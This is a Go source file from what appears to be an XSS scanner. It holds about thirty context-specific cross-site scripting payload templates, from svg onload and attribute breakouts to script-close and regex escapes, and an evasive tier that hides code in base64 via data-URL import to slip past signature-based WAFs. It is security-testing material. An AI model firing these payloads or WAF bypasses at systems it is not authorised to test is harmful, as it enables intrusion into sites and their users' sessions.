// Package payload selects and renders payloads by "reflection context + character survival".
//
// The traditional scanner approach is to fire all several hundred payloads: a large request
// volume, many false positives, and an easy way to trigger a WAF ban.
// This package takes a different line: first use one probe request to work out "where it lands,
// which characters survive", then send only the payloads that must hold in theory. Usually one
// injection point needs only one to three requests.
package payload

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"sort"
	"strings"

	"github.com/r1s1226/rscan/internal/model"
)

// CharSet describes which characters survive verbatim in the reflection. detect.Survival
// implements it.
type CharSet interface {
	Allows(chars ...byte) bool
}

// ScriptClose is the character sequence needed to close a script block.
//
// The trailing > is not included: in the HTML spec, </script followed by whitespace, a slash or
// > all count as a close, so this prefix is the thing to watch. Appending an ordinary letter
// after it during probing gives a completely inert probe -- it closes nothing and executes
// nothing, yet it still runs into any filter aimed at this string.
const ScriptClose = "</script"

// The remaining structural fragments that need whole-string confirmation.
//
// Only those an escape "really depends on" are listed: tag names, event attribute names,
// pseudo-protocols, the template interpolation opener.
// Listing one too many costs at most one extra confirmation request; listing one too few lets a
// whole class of false positives through.
const (
	SeqSvg       = "<svg"
	SeqImg       = "<img"
	SeqDetails   = "<details"
	SeqOnload    = "onload"
	SeqOnerror   = "onerror"
	SeqOntoggle  = "ontoggle"
	SeqOnfocus   = "onfocus"
	SeqAutofocus = "autofocus"
	SeqOnmouse   = "onmouseover"
	// SeqJavaScript deliberately takes the word only, without the colon.
	//
	// With the colon it becomes a classic WAF signature: one send and this source is on the
	// record, with no chance left of finding a bypass afterwards -- and the whole point of
	// reconnaissance mode is not to expose a signature.
	// The colon itself is already covered by the per-character probe, so the two together only
	// miss the kind of filter that "happens to watch exactly this adjacent form". That bit of
	// false negative buys not alarming the protection, which is worth it.
	SeqJavaScript = "javascript"
	SeqTmplSubst  = "${"
)

// SeqSet is an optional extension of CharSet: it answers whether a given multi-character
// sequence can pass through verbatim.
//
// Every character surviving on its own does not mean they survive joined together. The
// protection can perfectly well watch for one particular string, and a character probe is blind
// to that by construction -- it inserts a delimiter between every character, so that string
// never once appears adjacent.
//
// We got burned by this in a real test: the OpenerRedirect on cafe.example.com joined the
// parameter into a JS string, quotes and backslashes were both escaped, and the only way out
// was </script>. Yet < > / all survived when probed one by one, so it was judged exploitable.
// Only when it was actually sent did we find the server side watching for exactly the string
// </script -- the moment it appears, < is turned into &lt;, and case, space and slash variants
// are all blocked. That "High" finding simply does not go through.
type SeqSet interface {
	AllowsSeq(seq string) bool
}

// allowsSeq asks cs when it supports sequence judgement, and otherwise treats the answer as
// "allowed".
//
// Treating it as allowed keeps old callers' behaviour unchanged: when it cannot be asked, leave
// things as they were and still report what should be reported.
// Under-reporting beats over-reporting, but "not reporting because we could not ask" would take
// a whole batch of real vulnerabilities down with it.
func allowsSeqs(cs CharSet, seqs []string) bool {
	if len(seqs) == 0 {
		return true
	}
	ss, ok := cs.(SeqSet)
	if !ok {
		return true
	}
	for _, q := range seqs {
		if q != "" && !ss.AllowsSeq(q) {
			return false
		}
	}
	return true
}

// SeqsFor returns every sequence that may be used in a given context.
//
// The scanner uses it to decide which strings one confirmation probe should carry -- one
// request asks about all of them, instead of one send per sequence.
func SeqsFor(ctx model.Context) []string {
	seen := map[string]bool{}
	var out []string
	for i := range templates {
		if !templates[i].appliesTo(ctx) {
			continue
		}
		for _, q := range templates[i].RequiresSeqs {
			if q != "" && !seen[q] {
				seen[q] = true
				out = append(out, q)
			}
		}
	}
	sort.Strings(out)
	return out
}

const (
	phToken = "{{T}}"   // numeric token
	phTag   = "{{TAG}}" // the raw text tag name we are inside
	phQuote = "{{Q}}"   // the quote character of the current attribute
	phImp   = "{{IMP}}" // dynamically import a base64-encoded script
	bt      = "\x60"    // backtick
)

// NewToken generates the token used to verify execution.
//
// Digits only, deliberately. alert(748392615) needs no quote at all, and the quote is precisely
// the most commonly filtered character. Switch to a form like alert('abc') and, the moment the
// quotes are entity-encoded, the payload fails to execute on a syntax error; the scanner then
// misjudges a point that is "actually exploitable" as "not exploitable", producing a false
// negative.
func NewToken() string {
	var buf [8]byte
	if _, err := rand.Read(buf[:]); err != nil {
		return "191919191"
	}
	v := binary.LittleEndian.Uint64(buf[:]) % 900000000
	s := make([]byte, 0, 9)
	n := v + 100000000 // fixed at 9 digits, so a leading zero is not swallowed
	for _, d := range []uint64{100000000, 10000000, 1000000, 100000, 10000, 1000, 100, 10, 1} {
		s = append(s, byte('0'+(n/d)%10))
	}
	return string(s)
}

// Template is one payload template.
type Template struct {
	Name     string          // template name, as it appears in the report
	Contexts []model.Context // the reflection contexts it applies to
	Requires []byte          // the characters that must survive verbatim
	// RequiresSeqs is the list of multi-character sequences that must pass through verbatim.
	//
	// Every character surviving on its own does not mean they survive joined together: the
	// protection often watches the whole string.
	// On one and the same site we measured <img escaped, <svg let through, and three different
	// neutralising forms for </script (&lt;/script, </script, <\/script). A character probe
	// sees none of these differences -- it inserts a delimiter between every character, so
	// those few characters never once appear adjacent.
	RequiresSeqs []string
	Body         string // the template body, with placeholders
	Auto         bool   // triggers automatically, with no user interaction
	Note         string // the protection weakness this template targets
	Tier         Tier   // tier: the direct form or the evasive form
}

// Candidate is one rendered payload, ready to send as is.
type Candidate struct {
	Name  string
	Value string
	Token string
	// Locator is the plaintext string used to locate this payload's reflection site in the
	// response.
	//
	// In the direct form it is the token itself. The token of an encoded form is hidden inside
	// base64 and does not exist in the plaintext at all, so looking for the position by token
	// is bound to fail and the reflection-site verdict would misjudge it as "never landed". In
	// that case the base64 string is used to locate it instead.
	Locator  string
	Auto     bool
	Note     string
	Requires string
	Tier     Tier
}

// render renders the template into an actual payload.
func (t *Template) render(token, tag string, quote byte) string {
	s := t.Body
	if strings.Contains(s, phImp) {
		s = strings.ReplaceAll(s, phImp, importPayload(scriptB64(token)))
	}
	s = strings.ReplaceAll(s, phToken, token)
	if tag == "" {
		tag = "textarea"
	}
	s = strings.ReplaceAll(s, phTag, tag)
	if quote != 0 {
		s = strings.ReplaceAll(s, phQuote, string(quote))
	} else {
		s = strings.ReplaceAll(s, phQuote, "")
	}
	return s
}

// needs returns the template's full character requirement for the given quote style.
func (t *Template) needs(quote byte) []byte {
	req := append([]byte(nil), t.Requires...)
	if quote != 0 && strings.Contains(t.Body, phQuote) {
		req = append(req, quote)
	}
	return req
}

// Character constants. Quotes and the backslash always use the numeric form, to avoid escaping
// ambiguity at the source level.
const (
	chLT     = '<'
	chGT     = '>'
	chDQ     = 0x22 // double quote
	chSQ     = 0x27 // single quote
	chBT     = 0x60 // backtick
	chSlash  = '/'
	chLP     = '('
	chRP     = ')'
	chLB     = '{'
	chRB     = '}'
	chSemi   = ';'
	chEq     = '='
	chColon  = ':'
	chDash   = '-'
	chStar   = '*'
	chDollar = '$'
	chComma  = ','
	chSp     = ' '
)

// The set of attribute-like contexts. In these cases {{Q}} is replaced with the actual quote
// character, and with the empty string for an unquoted attribute, so one set of templates
// covers them all.
var attrCtx = []model.Context{
	model.CtxAttrDouble, model.CtxAttrSingle, model.CtxAttrUnquoted,
	model.CtxURLAttr, model.CtxEventHandler,
}

// templates is the full set of payload templates.
// Each one is annotated with the protection weakness it targets, because the report has to be
// able to spell out "why this one goes through".
var templates = []Template{
	// ---------- HTML text node ----------
	{
		Name: "html-svg-onload", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "<svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "neither tags nor event attributes are filtered",
	},
	{
		Name: "html-img-onerror", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqImg, SeqOnerror},
		Body:         "<img src=x onerror=alert(" + phToken + ")>",
		Auto:         true, Note: "an alternative tag when svg is blocked",
	},
	{
		Name: "html-script-tag", Contexts: []model.Context{model.CtxHTMLText},
		Requires: []byte{chLT, chGT, chSlash, chLP, chRP},
		// The payload carries its own <script opener and </script closer, so both strings must
		// pass through verbatim.
		RequiresSeqs: []string{ScriptClose},
		Body:         "<script>alert(" + phToken + ")</script>",
		Auto:         true, Note: "still usable when the equals sign and the space are filtered",
	},
	{
		Name: "html-svg-nospace", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "<svg/onload=alert(" + phToken + ")>",
		Auto:         true, Note: "a slash instead of a space, to bypass a blacklist that only filters spaces",
	},
	{
		Name: "html-svg-noparen", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chBT, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "<svg onload=alert" + bt + phToken + bt + ">",
		Auto:         true, Note: "a tagged template call, to bypass parenthesis filtering",
	},
	{
		Name: "html-details-ontoggle", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqDetails, SeqOntoggle},
		Body:         "<details open ontoggle=alert(" + phToken + ")>",
		Auto:         true, Note: "an alternative tag when img/svg is blocked",
	},

	// ---------- attribute value ----------
	{
		Name: "attr-break-tag", Contexts: attrCtx,
		Requires:     []byte{chGT, chLT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         phQuote + "><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "close the attribute and the tag, then insert a new tag",
	},
	{
		Name: "attr-autofocus", Contexts: attrCtx,
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqAutofocus, SeqOnfocus},
		Body:         phQuote + " autofocus onfocus=alert(" + phToken + ") x=" + phQuote,
		Auto:         true, Note: "closes the quote only and introduces no angle brackets, bypassing protection that filters angle brackets alone",
	},
	{
		Name: "attr-onmouseover", Contexts: attrCtx,
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqOnmouse},
		Body:         phQuote + " onmouseover=alert(" + phToken + ") x=" + phQuote,
		Auto:         false, Note: "needs a mouse hover to trigger, the fallback when autofocus does not apply",
	},
	{
		Name: "url-javascript", Contexts: []model.Context{model.CtxURLAttr},
		Requires:     []byte{chColon, chLP, chRP},
		RequiresSeqs: []string{SeqJavaScript},
		Body:         "javascript:alert(" + phToken + ")",
		Auto:         false, Note: "the URL attribute does not validate the protocol, needs a click or a navigation to trigger",
	},
	{
		Name: "event-direct", Contexts: []model.Context{model.CtxEventHandler},
		Requires: []byte{chLP, chRP, chSemi},
		Body:     ";alert(" + phToken + ");",
		Auto:     false, Note: "the reflection point is already inside an event handler, it is JS code without escaping",
	},

	// ---------- inside script ----------
	{
		Name: "js-close-script", Contexts: []model.Context{model.CtxScriptString, model.CtxScriptTmpl, model.CtxScriptBlock, model.CtxScriptComment, model.CtxScriptRegex},
		// A script block has only one way of closing, </script, so this string must pass
		// through verbatim.
		RequiresSeqs: []string{ScriptClose, SeqSvg, SeqOnload},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSp},
		Body:         "</script><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "a backend that only escapes JS strings and does not filter </script gets broken through here",
	},
	{
		Name: "js-str-break", Contexts: []model.Context{model.CtxScriptString, model.CtxScriptTmpl},
		Requires: []byte{chSemi, chLP, chRP, chSlash},
		Body:     phQuote + ";alert(" + phToken + ");//",
		Auto:     true, Note: "close the string, append a statement, a line comment eats the leftovers",
	},
	{
		Name: "js-str-arith", Contexts: []model.Context{model.CtxScriptString},
		Requires: []byte{chDash, chLP, chRP},
		Body:     phQuote + "-alert(" + phToken + ")-" + phQuote,
		Auto:     true, Note: "joins with a subtraction expression, bypassing semicolon filtering",
	},
	{
		Name: "js-template-subst", Contexts: []model.Context{model.CtxScriptTmpl},
		Requires:     []byte{chDollar, chLB, chRB, chLP, chRP},
		RequiresSeqs: []string{SeqTmplSubst},
		Body:         "${alert(" + phToken + ")}",
		Auto:         true, Note: "template literal interpolation, executes without closing a quote",
	},
	// The three ways out of a regex literal. What they share is that each must first close the
	// regex with a slash; what differs is what can be joined on afterwards -- and that depends
	// on where the regex sits.
	{
		Name: "js-regex-arith", Contexts: []model.Context{model.CtxScriptRegex},
		Requires: []byte{chSlash, chDash, chLP, chRP},
		Body:     "/-alert(" + phToken + ")-/",
		Auto:     true,
		Note:     "close the regex, then join on with a subtraction expression. The most position-tolerant one: it holds whether the regex is in a call argument or in an assignment",
	},
	{
		Name: "js-regex-comma", Contexts: []model.Context{model.CtxScriptRegex},
		Requires: []byte{chSlash, chComma, chLP, chRP},
		Body:     "/,alert(" + phToken + "),/",
		Auto:     true,
		Note:     "close the regex, then join on with a comma, which suits call-argument positions such as replace(/HERE/g,...)",
	},
	{
		Name: "js-regex-break", Contexts: []model.Context{model.CtxScriptRegex},
		Requires: []byte{chSlash, chSemi, chLP, chRP},
		Body:     "/;alert(" + phToken + ");//",
		Auto:     true,
		Note:     "close the regex, start a new statement directly, a line comment eats the wreckage. Only valid at a standalone statement position such as var re=/HERE/ -- a semicolon inside parentheses is a syntax error",
	},
	{
		Name: "js-bare", Contexts: []model.Context{model.CtxScriptBlock},
		Requires: []byte{chLP, chRP, chSemi},
		Body:     ";alert(" + phToken + ");",
		Auto:     true, Note: "the reflection point is already in a bare JS context, it is code directly",
	},
	{
		Name: "js-block-comment-out", Contexts: []model.Context{model.CtxScriptComment},
		Requires: []byte{chStar, chSlash, chLP, chRP, chSemi},
		Body:     "*/alert(" + phToken + ");/*",
		Auto:     true, Note: "close the block comment, then insert a statement",
	},

	// ---------- other RCDATA regions ----------
	{
		Name: "rcdata-close", Contexts: []model.Context{model.CtxRCDATA, model.CtxScriptData},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "</" + phTag + "><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "RCDATA regions such as textarea/title need the host tag closed first",
	},
	{
		Name: "style-close", Contexts: []model.Context{model.CtxStyleBlock},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "</style><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "close the style block, then insert a tag",
	},
	{
		Name: "comment-close", Contexts: []model.Context{model.CtxHTMLComment},
		Requires:     []byte{chDash, chGT, chLT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "--><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "close the HTML comment, then insert a tag",
	},
	{
		Name: "attrname-autofocus", Contexts: []model.Context{model.CtxAttrName},
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqAutofocus, SeqOnfocus},
		Body:         "autofocus onfocus=alert(" + phToken + ") x",
		Auto:         true, Note: "the reflection point is at an attribute name, append an event attribute directly",
	},
	{
		Name: "tagname-svg", Contexts: []model.Context{model.CtxTagName},
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqOnload},
		Body:         "svg onload=alert(" + phToken + ")",
		Auto:         true, Note: "the reflection point is at a tag name, name the tag and the event directly",
	},

	// ---------- evasive tier: enabled only after the direct form is blocked by the WAF ----------
	//
	// Everything in this tier hides the code to be executed entirely in base64 and executes it
	// by dynamically importing a data: URL. No keyword such as alert is visible in the request,
	// so a WAF that matches on signatures cannot block it. On one real target we measured a
	// plain alert, eval(atob()), Function(atob()), string concatenation and Unicode escapes all
	// blocked, and only this form got through.
	{
		Name: "js-str-import-b64", Tier: TierEvasive,
		Contexts: []model.Context{model.CtxScriptString},
		Requires: []byte{chDash, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chEq},
		Body:     phQuote + "-" + phImp + "-" + phQuote,
		Auto:     true, Note: "close the string, then join with a subtraction expression, with the whole code hidden in base64",
	},
	{
		Name: "js-block-import-b64", Tier: TierEvasive,
		Contexts: []model.Context{model.CtxScriptBlock, model.CtxEventHandler},
		Requires: []byte{chSemi, chLP, chRP, chSQ, chColon, chSlash, chComma, chEq},
		Body:     ";" + phImp + ";",
		Auto:     true, Note: "already in a JS context, run the base64 payload directly",
	},
	{
		Name: "js-tmpl-import-b64", Tier: TierEvasive,
		Contexts:     []model.Context{model.CtxScriptTmpl},
		Requires:     []byte{chDollar, chLB, chRB, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chEq},
		RequiresSeqs: []string{SeqTmplSubst},
		Body:         "${" + phImp + "}",
		Auto:         true, Note: "template literal interpolation runs the base64 payload",
	},
	{
		Name: "js-close-import-b64", Tier: TierEvasive,
		Contexts: []model.Context{model.CtxScriptString, model.CtxScriptTmpl, model.CtxScriptBlock, model.CtxScriptComment},
		Requires: []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSQ, chColon, chSemi, chComma, chSp},
		// This one also relies on </script to close the script block, and the payload body
		// itself is <img onerror.
		// Leave it undeclared and, once the direct one is stopped, the verdict would hold again
		// through this one -- yet both go through the same door.
		RequiresSeqs: []string{ScriptClose, SeqImg, SeqOnerror},
		Body:         "</script><img src=x onerror=" + phImp + ">",
		Auto:         true, Note: "close the script block, then use a base64 payload, avoiding the keyword signature inside an event attribute",
	},
	{
		Name: "html-import-b64", Tier: TierEvasive,
		Contexts:     []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chSp},
		RequiresSeqs: []string{SeqImg, SeqOnerror},
		Body:         "<img src=x onerror=" + phImp + ">",
		Auto:         true, Note: "tag injection combined with a base64 payload",
	},
	{
		Name: "attr-import-b64", Tier: TierEvasive,
		Contexts:     attrCtx,
		Requires:     []byte{chEq, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chSp},
		RequiresSeqs: []string{SeqAutofocus, SeqOnfocus},
		Body:         phQuote + " autofocus onfocus=" + phImp + " x=" + phQuote,
		Auto:         true, Note: "close the quote, then append an event attribute, with the whole payload in base64",
	},
	{
		Name: "rcdata-import-b64", Tier: TierEvasive,
		Contexts:     []model.Context{model.CtxRCDATA, model.CtxScriptData},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSQ, chColon, chSemi, chComma, chSp},
		RequiresSeqs: []string{SeqImg, SeqOnerror},
		Body:         "</" + phTag + "><img src=x onerror=" + phImp + ">",
		Auto:         true, Note: "close the RCDATA region, then use a base64 payload",
	},
}

// Select picks the usable payloads for one reflection site.
//
// Only templates whose "required characters all survive verbatim" are selected, so every one
// sent should hold in theory. If no execution is observed after sending, something else is at
// work -- front-end framework escaping, CSP or another protection -- and that information is
// worth recording too.
//
// Results are sorted automatically-triggerable first, fewest required characters first;
// limit <= 0 means unlimited.
func Select(ctx model.Context, quote byte, tagName string, cs CharSet, limit int) []Candidate {
	return SelectTier(ctx, quote, tagName, cs, limit, TierDirect)
}

// SelectTier picks payloads within the given tier.
//
// The point of tiering: the direct form is short and readable, so the reproduction command in
// the report can be understood at a glance, which is why it alone is used by default.
// Only when the direct form is blocked by the WAF on a signature is the evasive tier reached
// for.
// Done the other way round, every report would be one long string of base64 and the developers
// would have no idea what happened.
func SelectTier(ctx model.Context, quote byte, tagName string, cs CharSet, limit int, tier Tier) []Candidate {
	type scored struct {
		t    *Template
		need []byte
	}
	var pool []scored

	for i := range templates {
		t := &templates[i]
		if t.Tier != tier || !t.appliesTo(ctx) {
			continue
		}
		need := t.needs(quote)
		if !cs.Allows(need...) {
			continue
		}
		if !allowsSeqs(cs, t.RequiresSeqs) {
			continue
		}
		pool = append(pool, scored{t: t, need: need})
	}

	// The sort compares one dimension only: whether it can trigger automatically. The rest of
	// the order comes from the declaration order in templates, kept by SliceStable. That way
	// the preference can be written straight into the template list, instead of being guessed
	// from an indirect measure like "depends on the fewest characters". For example:
	// <script>alert()</script> depends on fewer characters, but it does not execute at all in
	// an innerHTML injection scenario, whereas <svg onload> executes in both scenarios, so svg
	// must come first.
	sort.SliceStable(pool, func(i, j int) bool {
		if pool[i].t.Auto != pool[j].t.Auto {
			return pool[i].t.Auto
		}
		return false
	})

	if limit > 0 && len(pool) > limit {
		pool = pool[:limit]
	}

	out := make([]Candidate, 0, len(pool))
	for _, p := range pool {
		token, locator := NewToken(), ""
		if strings.Contains(p.t.Body, phImp) {
			// The token of an encoded form is hidden inside base64 and does not exist in the
			// plaintext response at all, so locating by token is bound to fail.
			//
			// The locator takes the whole import(...) call rather than the base64 string on
			// its own: the base64 string sits inside a single-quoted string, so the context
			// would be judged a "JS string", that is, not executable; whereas the word import
			// itself lands in a bare JS position, which is the correct verdict.
			token = cleanToken()
			locator = importPayload(scriptB64(token))
		} else {
			locator = token
		}
		out = append(out, Candidate{
			Name:     p.t.Name,
			Value:    p.t.render(token, tagName, quote),
			Token:    token,
			Locator:  locator,
			Auto:     p.t.Auto,
			Note:     p.t.Note,
			Requires: string(p.need),
			Tier:     p.t.Tier,
		})
	}
	return out
}

// CountTier returns the number of templates in the given tier.
func CountTier(tier Tier) int {
	n := 0
	for i := range templates {
		if templates[i].Tier == tier {
			n++
		}
	}
	return n
}

func (t *Template) appliesTo(ctx model.Context) bool {
	for _, c := range t.Contexts {
		if c == ctx {
			return true
		}
	}
	return false
}

// Count returns the total number of templates.
func Count() int { return len(templates) }

// Names returns every template name, which helps with self-checks and documentation
// generation.
func Names() []string {
	out := make([]string, 0, len(templates))
	for i := range templates {
		out = append(out, templates[i].Name)
	}
	return out
}

// ContextsCovered returns every context covered by at least one template.
func ContextsCovered() map[model.Context]int {
	out := map[model.Context]int{}
	for i := range templates {
		for _, c := range templates[i].Contexts {
			out[c]++
		}
	}
	return out
}

// Tier is a payload's tier.
type Tier int

const (
	// TierDirect is the direct form. Preferred: short, readable, and the reproduction command
	// can be understood at a glance.
	TierDirect Tier = iota
	// TierEvasive is the mutated form, used to bypass a WAF that blocks on signatures.
	//
	// It is enabled only after the direct form is blocked. Payloads of this kind hide the code
	// to be executed entirely in base64, no keyword such as alert is visible in the request,
	// and the WAF's signature matching therefore fails.
	// The cost is that they are longer and harder to read, so they are not the first choice.
	TierEvasive
)

// importPayload builds the "dynamically import a base64 script" form.
//
// This is the only form measured to pass through one real target's WAF: at the same injection
// point a plain alert(), eval(atob()), Function(atob()), string concatenation and Unicode
// escapes were all blocked, and only this one got through. The reason is that the whole code
// sits in base64, so no keyword that signature matching can catch appears in the request.
func importPayload(b64 string) string {
	q := string(rune(0x27))
	return "import(" + q + "data:application/javascript;base64," + b64 + q + ")"
}

// scriptB64 returns the base64 encoding of alert(token).
func scriptB64(token string) string {
	return base64.StdEncoding.EncodeToString([]byte("alert(" + token + ")"))
}

// cleanToken generates a token whose base64 encoding contains no plus sign and no slash.
//
// Only then is the required character set deterministic. A + or / turning up occasionally in
// the base64 would make one and the same template usable sometimes and not others, which is
// both hard to judge and hard to reproduce.
func cleanToken() string {
	for i := 0; i < 64; i++ {
		t := NewToken()
		if !strings.ContainsAny(scriptB64(t), "+/") {
			return t
		}
	}
	return NewToken()
}

// suggestToken is the placeholder value used in suggested payloads.
//
// 1 rather than a random number, so a person understands it at a glance and can rewrite it by
// hand easily. When filing a report it is usually swapped for alert(document.domain), which
// says more about the scope of the impact.
const suggestToken = "1"

// Suggest returns the payloads suggested for manual verification, and sends no request at all.
//
// This is the output of the default mode. The scanner uses harmless probes only, to confirm
// "injection is possible here, these characters survive"; the real attack payload is left for a
// person to fire.
//
// The reason for this is a practical one: fire a payload carrying alert and the WAF recognises
// it by signature at once -- at best it is blocked, at worst the policy for the whole source IP
// is tightened and even reconnaissance becomes impossible afterwards.
// Bypassing a WAF, meanwhile, depends heavily on the specific situation, and a person is more
// efficient at it than brute-forcing variants.
// The scanner's job is to establish the context and the character survival, and to leave the
// last step to a person.
func Suggest(ctx model.Context, quote byte, tagName string, cs CharSet, limit int) []string {
	var out []string
	seen := map[string]bool{}

	for _, tier := range []Tier{TierDirect, TierEvasive} {
		for i := range templates {
			t := &templates[i]
			if t.Tier != tier || !t.appliesTo(ctx) {
				continue
			}
			if !cs.Allows(t.needs(quote)...) {
				continue
			}
			v := t.render(suggestToken, tagName, quote)
			if seen[v] {
				continue
			}
			seen[v] = true
			out = append(out, v)
			if limit > 0 && len(out) >= limit {
				return out
			}
		}
	}
	return out
}

// Feasible reports whether a usable payload exists for the given context and character
// survival.
// This is the criterion for "can it be exploited" in reconnaissance mode, and it needs no
// actual request.
func Feasible(ctx model.Context, quote byte, cs CharSet) bool {
	return FeasibleTier(ctx, quote, cs, TierDirect) || FeasibleTier(ctx, quote, cs, TierEvasive)
}

// FeasibleTier reports whether a usable payload exists within the given tier.
//
// Distinguishing the tiers matters: if the direct form alone already holds, there is
// essentially no protection here; if only the evasive form holds, filtering exists but is
// incomplete, and both the severity rating and the remediation advice differ.
func FeasibleTier(ctx model.Context, quote byte, cs CharSet, tier Tier) bool {
	for i := range templates {
		t := &templates[i]
		if t.Tier != tier || !t.appliesTo(ctx) {
			continue
		}
		// Both gates, characters and sequences, must be passed.
		//
		// The criterion here must be the same one SelectTier uses, otherwise the
		// self-contradiction appears where "the verdict says it goes through, yet not one
		// payload can be selected".
		if cs.Allows(t.needs(quote)...) && allowsSeqs(cs, t.RequiresSeqs) {
			return true
		}
	}
	return false
}
